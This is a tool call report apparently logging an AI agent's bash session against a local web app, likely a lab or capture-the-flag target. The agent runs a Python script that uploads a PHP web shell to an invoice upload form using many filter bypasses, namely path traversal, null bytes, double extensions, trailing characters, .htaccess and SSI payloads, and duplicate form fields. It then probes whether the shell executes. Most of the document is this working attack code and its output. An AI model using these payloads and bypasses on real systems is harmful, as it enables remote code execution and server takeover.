# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-2-5
- **Identifier**: upload_pdf_path_traversal_and_
- **Call ID**: 3IgBE82aqnI1arLoPddIh9cSvc2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    python3 << 'PYEOF'
    import urllib.request, urllib.parse, sys, os

    base = 'http://127.0.0.1:32799'
    cookie = 'PHPSESSID=od7t89llivvqlqtqjgcgd0uv9g'
    upload_url = f'{base}/upload.php'

    def upload_file_raw(filename, content, content_type='application/pdf'):
        """Upload with raw multipart, full control over filename bytes"""
        boundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW'
        # Build multipart body manually for precise filename control
        part = f'--{boundary}\r\nContent-Disposition: form-data; name="invoice"; filename="{filename}"\r\nContent-Type: {content_type}\r\n\r\n'.encode() + content + f'\r\n--{boundary}--\r\n'.encode()
        req = urllib.request.Request(upload_url, data=part, method='POST')
        req.add_header('Content-Type', f'multipart/form-data; boundary={boundary}')
        req.add_header('Cookie', cookie)
        req.add_header('User-Agent', 'Mozilla/5.0')
        try:
            resp = urllib.request.urlopen(req, timeout=10)
            return resp.status, resp.read().decode()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode() if hasattr(e,'read') else str(e)
        except Exception as e:
            return None, str(e)

    def get_url(path):
        try:
            req = urllib.request.Request(f'{base}{path}')
            req.add_header('Cookie', cookie)
            resp = urllib.request.urlopen(req, timeout=5)
            return resp.status, resp.read().decode()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode()[:300] if hasattr(e,'read') else ''
        except Exception as e:
            return None, str(e)

    webshell = b'<?php system($_GET["cmd"]); ?>'
    gif_webshell = b'GIF89a\n<?php system($_GET["cmd"]); ?>'

    print("=" * 70)
    print("[*] UPLOAD VECTOR TESTS - server checks .pdf extension")
    print("=" * 70)

    # Test 1: Path traversal in filename
    print("\n[Test 1] Path traversal - write to web root")
    traversal_tests = [
        ("../../../var/www/html/shell.php", webshell, "traversal to webroot"),
        ("../../shell.php", webshell, "traversal up 2"),
        ("../shell.php", webshell, "traversal up 1"),
        ("/var/www/html/shell.php", webshell, "absolute path"),
        ("shell.php%00.pdf", webshell, "null byte before .pdf"),
        ("shell.php\x00.pdf", webshell, "actual null byte .pdf"),
        ("shell.pdf.php", webshell, "pdf then php ext"),
        ("shell.pdf.jpg", webshell, "pdf then jpg"),
        ("shell.pdf\n.php", webshell, "newline injection"),
        ("shell.php.pdf", webshell, "php before pdf (ends .pdf)"),
    ]
    for fname, content, desc in traversal_tests:
        status, body = upload_file_raw(fname, content)
        print(f"  [{status}] {desc:40s} fn={repr(fname[:40])}")
        if "successfully" in body.lower() or "uploaded" in body.lower():
            print(f"       -> {body[:200]}")
        elif "failed" in body.lower() or "error" in body.lower() or "invalid" in body.lower():
            print(f"       -> {body[:150]}")

    # Test 2: Try to access uploaded files at /uploaded_invoices/
    print("\n[Test 2] Check /uploaded_invoices/ directory access")
    access_paths = [
        '/uploaded_invoices/',
        '/uploaded_invoices/shell.php',
        '/uploaded_invoices/shell.php.pdf',
        '/uploaded_invoices/shell.pdf.php',
        '/uploaded_invoices/test.pdf',
        '/uploaded_invoices/shell.pdf',
        '/uploaded_invoices/shell',
        '/uploaded_invoices/shell.php%00.pdf',
    ]
    for p in access_paths:
        s, b = get_url(p)
        if s != 404:
            print(f"  {p} -> {s}: {b[:150]}")

    # Test 3: Try Apache SSI (Server Side Includes)
    print("\n[Test 3] SSI injection via .pdf (if server has XBitHack/IncludesNOEXEC)")
    ssi_payload = b'<!--#exec cmd="id" -->\nGIF89a'
    status, body = upload_file_raw("ssi_test.pdf", ssi_payload)
    print(f"  Upload ssi_test.pdf -> {status}: {body[:150]}")

    # Test 4: Try .htaccess upload (might bypass extension check via name manipulation)
    print("\n[Test 4] .htaccess variants")
    htaccess_tests = [
        (".htaccess", b"AddType application/x-httpd-php .pdf\n", "direct .htaccess"),
        (".htaccess.pdf", b"AddType application/x-httpd-php .pdf\n", ".htaccess.pdf"),
        ("htaccess.pdf", b"AddType application/x-httpd-php .pdf\n", "htaccess.pdf"),
    ]
    for fname, content, desc in htaccess_tests:
        status, body = upload_file_raw(fname, content)
        print(f"  {desc:25s} -> [{status}] {body[:100]}")

    # Test 5: Try semicolon (IIS trick) and case variations
    print("\n[Test 5] Extension case + semicolon variants")
    case_tests = [
        "shell.PDF", "shell.Pdf", "shell.pdF",
        "shell.php;", "shell.pdf;",
        "shell.pdf.",  # trailing dot
        "shell.pdf  ",  # trailing spaces
        "shell.pdf\t",  # trailing tab
        "shell.pdf\r",  # trailing CR
    ]
    for fname in case_tests:
        status, body = upload_file_raw(fname, webshell)
        marker = "OK" if ("success" in body.lower() or "uploaded" in body.lower()) else "FAIL"
        print(f"  [{marker}] {repr(fname):30s} -> {body[:100]}")

    # Test 6: Try uploading with content-disposition tricks
    print("\n[Test 6] Content-Disposition tricks")
    boundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW'
    # Try filename* parameter (RFC 5987 encoding)
    raw_body = f'--{boundary}\r\nContent-Disposition: form-data; name="invoice"; filename*=UTF-8\'\'shell.php\r\nContent-Type: application/pdf\r\n\r\n'.encode() + webshell + f'\r\n--{boundary}--\r\n'.encode()
    req = urllib.request.Request(upload_url, data=raw_body, method='POST')
    req.add_header('Content-Type', f'multipart/form-data; boundary={boundary}')
    req.add_header('Cookie', cookie)
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        print(f"  filename* UTF-8 -> {resp.read().decode()[:150]}")
    except urllib.error.HTTPError as e:
        print(f"  filename* UTF-8 -> {e.code}: {e.read().decode()[:150]}")
    except Exception as e:
        print(f"  filename* UTF-8 -> {e}")

    # Test 7: Double Content-Disposition field
    raw_body2 = f'--{boundary}\r\nContent-Disposition: form-data; name="invoice"; filename="shell.php"\r\nContent-Type: application/pdf\r\n\r\n'.encode() + webshell + f'\r\n--{boundary}\r\nContent-Disposition: form-data; name="invoice"; filename="test.pdf"\r\nContent-Type: application/pdf\r\n\r\n'.encode() + webshell + f'\r\n--{boundary}--\r\n'.encode()
    req = urllib.request.Request(upload_url, data=raw_body2, method='POST')
    req.add_header('Content-Type', f'multipart/form-data; boundary={boundary}')
    req.add_header('Cookie', cookie)
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        print(f"  Double field -> {resp.read().decode()[:150]}")
    except urllib.error.HTTPError as e:
        print(f"  Double field -> {e.code}: {e.read().decode()[:150]}")

    # Test 8: Check if the uploaded PDF in /uploaded_invoices/ is executable
    # (maybe the server has AddType for the uploads dir)
    print("\n[Test 8] Upload test.pdf with PHP and check if it executes")
    test_pdf_php = b'%PDF-1.4\n<?php system($_GET["cmd"]); ?>\n'
    status, body = upload_file_raw("invoice_test.pdf", test_pdf_php)
    print(f"  Upload -> {status}: {body[:150]}")

    # Try accessing it
    for p in ['/uploaded_invoices/invoice_test.pdf', '/uploaded_invoices/invoice_test.pdf?cmd=id',
              '/uploaded_invoices/invoice_test', '/uploaded_invoices/invoice_test.php']:
        s, b = get_url(p)
        print(f"  GET {p} -> {s}")
        if s == 200:
            print(f"    Body: {b[:200]}")

    # Test 9: Try to find Apache config that might make .pdf executable
    print("\n[Test 9] Test .pdf.php double ext (ends with .pdf for check)")
    for fname in ["evil.pdf.php", "evil.php.pdf", "evil.pHp", "evil.phtml"]:
        status, body = upload_file_raw(fname, webshell)
        print(f"  {fname:20s} -> {status}: {body[:100]}")

    # Test 10: Try accessing with different extensions
    print("\n[Test 10] Check if uploaded files are renamed or stored as-is")
    # First upload a unique name
    unique_name = "test12345.pdf"
    status, body = upload_file_raw(unique_name, b"test content")
    print(f"  Upload {unique_name} -> {status}: {body}")
    # Check what paths the file is accessible at
    for p in [f'/uploaded_invoices/{unique_name}', f'/uploaded_invoices/', f'/{unique_name}']:
        s, b = get_url(p)
        if s != 404:
            print(f"  {p} -> {s}: {b[:150]}")

    print("\n[-] Done.")
    PYEOF
shell: ""
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 20 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2845073204.sh
[info] Stdout(stream):
======================================================================
[*] UPLOAD VECTOR TESTS - server checks .pdf extension
======================================================================

[Test 1] Path traversal - write to web root
  [200] traversal to webroot                     fn='../../../var/www/html/shell.php'
       -> Upload failed. Allowed file types: pdf
  [200] traversal up 2                           fn='../../shell.php'
       -> Upload failed. Allowed file types: pdf
  [200] traversal up 1                           fn='../shell.php'
       -> Upload failed. Allowed file types: pdf
  [200] absolute path                            fn='/var/www/html/shell.php'
       -> Upload failed. Allowed file types: pdf
  [200] null byte before .pdf                    fn='shell.php%00.pdf'
       -> File is successfully uploaded to /uploaded_invoices/
  [200] actual null byte .pdf                    fn='shell.php\x00.pdf'
       -> Upload failed. Allowed file types: pdf
  [200] pdf then php ext                         fn='shell.pdf.php'
       -> File is successfully uploaded to /uploaded_invoices/
  [200] pdf then jpg                             fn='shell.pdf.jpg'
       -> File is successfully uploaded to /uploaded_invoices/
  [200] newline injection                        fn='shell.pdf\n.php'
       -> File is successfully uploaded to /uploaded_invoices/
  [200] php before pdf (ends .pdf)               fn='shell.php.pdf'
       -> File is successfully uploaded to /uploaded_invoices/

[Test 2] Check /uploaded_invoices/ directory access
  /uploaded_invoices/ -> 200: <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<html>
 <head>
  <title>Index of /uploaded_invoices</title>
 </head>
 <body>
<h1>Index of /upl
  /uploaded_invoices/shell.php.pdf -> 200: <?php system($_GET["cmd"]); ?>
  /uploaded_invoices/shell.pdf.php -> 200: 
  /uploaded_invoices/test.pdf -> 200: <?php system($_GET["cmd"]); ?>
  /uploaded_invoices/shell.pdf -> 200: <?php system($_GET["cmd"]); ?>

[Test 3] SSI injection via .pdf (if server has XBitHack/IncludesNOEXEC)
  Upload ssi_test.pdf -> 200: File is successfully uploaded to /uploaded_invoices/

[Test 4] .htaccess variants
  direct .htaccess          -> [200] Upload failed. Allowed file types: pdf
  .htaccess.pdf             -> [200] File is successfully uploaded to /uploaded_invoices/
  htaccess.pdf              -> [200] File is successfully uploaded to /uploaded_invoices/

[Test 5] Extension case + semicolon variants
  [FAIL] 'shell.PDF'                    -> Upload failed. Allowed file types: pdf
  [FAIL] 'shell.Pdf'                    -> Upload failed. Allowed file types: pdf
  [FAIL] 'shell.pdF'                    -> Upload failed. Allowed file types: pdf
  [FAIL] 'shell.php;'                   -> Upload failed. Allowed file types: pdf
  [OK] 'shell.pdf;'                   -> File is successfully uploaded to /uploaded_invoices/
  [OK] 'shell.pdf.'                   -> File is successfully uploaded to /uploaded_invoices/
  [OK] 'shell.pdf  '                  -> File is successfully uploaded to /uploaded_invoices/
  [OK] 'shell.pdf\t'                  -> File is successfully uploaded to /uploaded_invoices/
  [OK] 'shell.pdf\r'                  -> File is successfully uploaded to /uploaded_invoices/

[Test 6] Content-Disposition tricks
  filename* UTF-8 -> There is some error in the file upload. Please check the following error.<br>Error:
  Double field -> File is successfully uploaded to /uploaded_invoices/

[Test 8] Upload test.pdf with PHP and check if it executes
  Upload -> 200: File is successfully uploaded to /uploaded_invoices/
  GET /uploaded_invoices/invoice_test.pdf -> 200
    Body: %PDF-1.4
<?php system($_GET["cmd"]); ?>

  GET /uploaded_invoices/invoice_test.pdf?cmd=id -> 200
    Body: %PDF-1.4
<?php system($_GET["cmd"]); ?>

  GET /uploaded_invoices/invoice_test -> 404
  GET /uploaded_invoices/invoice_test.php -> 404

[Test 9] Test .pdf.php double ext (ends with .pdf for check)
  evil.pdf.php         -> 200: File is successfully uploaded to /uploaded_invoices/
  evil.php.pdf         -> 200: File is successfully uploaded to /uploaded_invoices/
  evil.pHp             -> 200: Upload failed. Allowed file types: pdf
  evil.phtml           -> 200: Upload failed. Allowed file types: pdf

[Test 10] Check if uploaded files are renamed or stored as-is
  Upload test12345.pdf -> 200: File is successfully uploaded to /uploaded_invoices/
  /uploaded_invoices/test12345.pdf -> 200: test content
  /uploaded_invoices/ -> 200: <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<html>
 <head>
  <title>Index of /uploaded_invoices</title>
 </head>
 <body>
<h1>Index of /upl

[-] Done.

[info] Execution completed in 0s
``````````

## STDERR

(empty)
